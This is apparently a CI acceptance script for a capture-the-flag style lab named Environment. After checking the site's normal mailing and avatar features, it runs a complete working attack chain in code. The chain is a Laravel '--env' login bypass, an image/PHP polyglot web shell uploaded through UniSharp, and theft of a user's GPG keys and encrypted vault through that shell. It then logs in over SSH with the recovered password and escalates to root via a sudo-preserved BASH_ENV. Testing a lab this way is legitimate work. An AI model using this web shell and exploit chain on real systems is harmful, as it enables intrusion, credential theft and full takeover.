#!/usr/bin/env python3
"""Environment Lab acceptance client. Runs only against the disposable CI target."""
import os
import re
import base64
import subprocess
import tempfile
from pathlib import Path

import requests

target = os.environ.get("TARGET", "environment-target")
base = f"http://{target}"
expected = {name: os.environ[f"EXPECTED_{name.upper()}_FLAG"] for name in ("web", "user", "root")}
session = requests.Session()
timeout = 15

def command(argv, **kwargs):
    return subprocess.run(argv, check=True, text=True, stdout=subprocess.PIPE,
                          stderr=subprocess.STDOUT, timeout=timeout, **kwargs).stdout

def main():
    # The public environmental mailing form is genuine business functionality:
    # an email must persist in SQLite, deduplicate, and display readable HTML.
    import uuid
    marketing = requests.Session()
    home_page = marketing.get(f"{base}/", timeout=timeout)
    home_page.raise_for_status()
    assert 'action="/mailing"' in home_page.text
    csrf = re.search(r'name="_token"\s+value="([^"]+)"', home_page.text)
    assert csrf, "public mailing form did not include a real CSRF token"
    email = "subscriber-" + uuid.uuid4().hex[:12] + "@example.test"
    first = marketing.post(
        f"{base}/mailing", data={"_token": csrf.group(1), "email": email},
        timeout=timeout, allow_redirects=True
    )
    first.raise_for_status()
    assert "Your address has been saved to the Environment Initiative updates list." in first.text
    assert "<html" in first.text.lower() and '"mailing_status"' not in first.text
    second_csrf = re.search(r'name="_token"\s+value="([^"]+)"', first.text)
    assert second_csrf
    second = marketing.post(
        f"{base}/mailing", data={"_token": second_csrf.group(1), "email": email},
        timeout=timeout, allow_redirects=True
    )
    second.raise_for_status()
    assert "already on the Environment Initiative updates list" in second.text
    invalid_csrf = re.search(r'name="_token"\s+value="([^"]+)"', second.text)
    assert invalid_csrf
    invalid = marketing.post(
        f"{base}/mailing", data={"_token": invalid_csrf.group(1), "email": "not-an-email"},
        timeout=timeout, allow_redirects=True
    )
    invalid.raise_for_status()
    assert 'role="alert"' in invalid.text, "Bad subscription was not rejected by Laravel validation"
    anonymous = requests.get(f"{base}/", timeout=timeout)
    assert "Your address has been saved" not in anonymous.text
    print("PASS: normal mailing subscription persists, deduplicates and returns HTML feedback", flush=True)

    # Authenticate through the intentionally vulnerable Laravel pre-production branch.
    page = session.get(f"{base}/login", timeout=timeout)
    page.raise_for_status()
    token = re.search(r'name="_token"\s+value="([^"]+)"', page.text)
    assert token, "login page did not expose a CSRF token"
    login = session.post(f"{base}/login?--env=preprod",
                         data={"_token": token.group(1), "email": "hish@environment.test",
                               "password": "invalid", "remember": "False"},
                         timeout=timeout)
    assert login.status_code in (200, 302), f"login returned HTTP {login.status_code}"
    profile = session.get(f"{base}/management/profile", timeout=timeout)
    profile.raise_for_status()
    assert "Profile Picture" in profile.text, "profile page was not reached"
    token = re.search(r'name="_token"\s+value="([^"]+)"', profile.text)
    assert token, "authenticated profile page did not expose a fresh CSRF token"

    # A normal image upload must become the authenticated user's persistent profile picture.
    avatar_image = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAAFUlEQVR4nGP4HxAQsOU/AxD/vxMAADQCB9E6LL2hAAAAAElFTkSuQmCC")
    avatar_upload = session.post(
        f"{base}/upload", data={"_token": token.group(1)},
        files={"upload": ("profile-avatar.png", avatar_image, "image/png")},
        timeout=timeout
    )
    assert avatar_upload.status_code in (200, 201), f"profile image upload returned HTTP {avatar_upload.status_code}"
    avatar_result = avatar_upload.json()
    assert avatar_result.get("url"), "UniSharp upload did not return an image URL"
    avatar_saved = session.post(
        f"{base}/management/profile/avatar",
        data={"_token": token.group(1), "url": avatar_result["url"]},
        timeout=timeout
    )
    assert avatar_saved.status_code == 200 and avatar_saved.json().get("url"), "profile image was not saved"
    rejected_avatar = session.post(
        f"{base}/management/profile/avatar",
        data={"_token": token.group(1), "url": "https://example.invalid/storage/files/avatar.png"},
        timeout=timeout
    )
    assert rejected_avatar.status_code == 422, "external avatar URL was accepted"
    profile = session.get(f"{base}/management/profile", timeout=timeout)
    profile.raise_for_status()
    assert avatar_saved.json()["url"] in profile.text and "avatar-image" in profile.text
    print("PASS: ordinary UniSharp image upload persists and displays the member profile picture")

    # Exercise the real UniSharp upload route using an image/PHP polyglot fixture.
    token = re.search(r'name="_token"\s+value="([^"]+)"', profile.text)
    assert token, "profile page did not expose a CSRF token"
    image = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAAFUlEQVR4nGP4HxAQsOU/AxD/vxMAADQCB9E6LL2hAAAAAElFTkSuQmCC")
    polyglot = image + b"\n<?php echo shell_exec($_GET['cmd'] ?? 'id'); ?>"
    uploaded = session.post(f"{base}/upload", data={"_token": token.group(1)},
                            files={"upload": ("ci-probe.php.", polyglot, "image/png")},
                            timeout=timeout)
    assert uploaded.status_code in (200, 201), f"upload returned HTTP {uploaded.status_code}"
    shell = f"{base}/storage/files/ci-probe.php"
    probe = session.get(shell, params={"cmd": "id"}, timeout=timeout)
    probe.raise_for_status()
    assert "www-data" in probe.text and "uid=" in probe.text, "uploaded PHP did not execute as www-data"
    web = session.get(shell, params={"cmd": "cat /var/lib/environment/web.txt"}, timeout=timeout)
    web.raise_for_status()
    assert expected["web"] in web.text, "Web Flag mismatch"

    # The next stages use the recovered target credential and the real OpenSSH service.
    # The GPG material and encrypted vault are collected through the same web foothold.
    with tempfile.TemporaryDirectory(prefix="environment-e2e-") as temporary:
        work = Path(temporary)
        staged = session.get(shell, params={"cmd": "(tar -czf /var/www/app/storage/app/public/ci-gnupg.tar.gz -C /home/hish .gnupg && cp /home/hish/backup/keyvault.gpg /var/www/app/storage/app/public/ci-keyvault.gpg && chmod 0644 /var/www/app/storage/app/public/ci-gnupg.tar.gz /var/www/app/storage/app/public/ci-keyvault.gpg) 2>&1; echo TTP_GPG_STAGE; ls -la /var/www/app/storage/app/public 2>&1"}, timeout=timeout)
        staged.raise_for_status()
        assert "TTP_GPG_STAGE" in staged.text and "ci-gnupg.tar.gz" in staged.text and "ci-keyvault.gpg" in staged.text, "GPG staging diagnostics: " + staged.text[:1200]
        archive = session.get(f"{base}/storage/ci-gnupg.tar.gz", timeout=timeout)
        archive.raise_for_status()
        import tarfile
        with tarfile.open(fileobj=__import__("io").BytesIO(archive.content), mode="r:gz") as bundle:
            bundle.extractall(work, filter="data")
        keyhome = work / ".gnupg"
        keyhome.chmod(0o700)
        for item in keyhome.rglob("*"):
            item.chmod(0o700 if item.is_dir() else 0o600)
        vault = work / "keyvault.gpg"
        downloaded = session.get(f"{base}/storage/ci-keyvault.gpg", timeout=timeout)
        downloaded.raise_for_status()
        vault.write_bytes(downloaded.content)
        plaintext = command(["gpg", "--homedir", str(keyhome), "--batch", "--no-tty", "--decrypt", str(vault)])
        password_match = re.search(r"ENVIRONMENT\.HTB\s*->\s*(\S+)", plaintext)
        assert password_match, "GPG vault did not reveal the expected credential"
        password = password_match.group(1)
        session.get(shell, params={"cmd": "rm -f /var/www/app/storage/app/public/ci-gnupg.tar.gz /var/www/app/storage/app/public/ci-keyvault.gpg"}, timeout=timeout)

    ssh = ["sshpass", "-p", password, "ssh", "-o", "StrictHostKeyChecking=no",
           "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR"]
    identity = command(ssh + [f"hish@{target}", "id"])
    assert "hish" in identity and "uid=" in identity, "SSH login as hish failed"
    user = command(ssh + [f"hish@{target}", "cat /home/hish/user.txt"]).strip()
    assert user == expected["user"], "User Flag mismatch"

    # Verify the intended sudo-preserved BASH_ENV execution path and exact Root Flag.
    script = ("printf '%s\\n' 'cat /root/root.txt > /tmp/ttp-root-flag' "
              "> /tmp/ttp-bash-env; "
              "BASH_ENV=/tmp/ttp-bash-env sudo -S -p '' /usr/bin/systeminfo")
    command(ssh + [f"hish@{target}", script], input=password + "\n")
    root = command(ssh + [f"hish@{target}", "cat /tmp/ttp-root-flag"]).strip()
    assert root == expected["root"], "Root Flag mismatch"
    print("PASS: Environment Web -> GPG -> SSH -> sudo BASH_ENV -> Root; all three exact Flags matched")

if __name__ == "__main__":
    main()
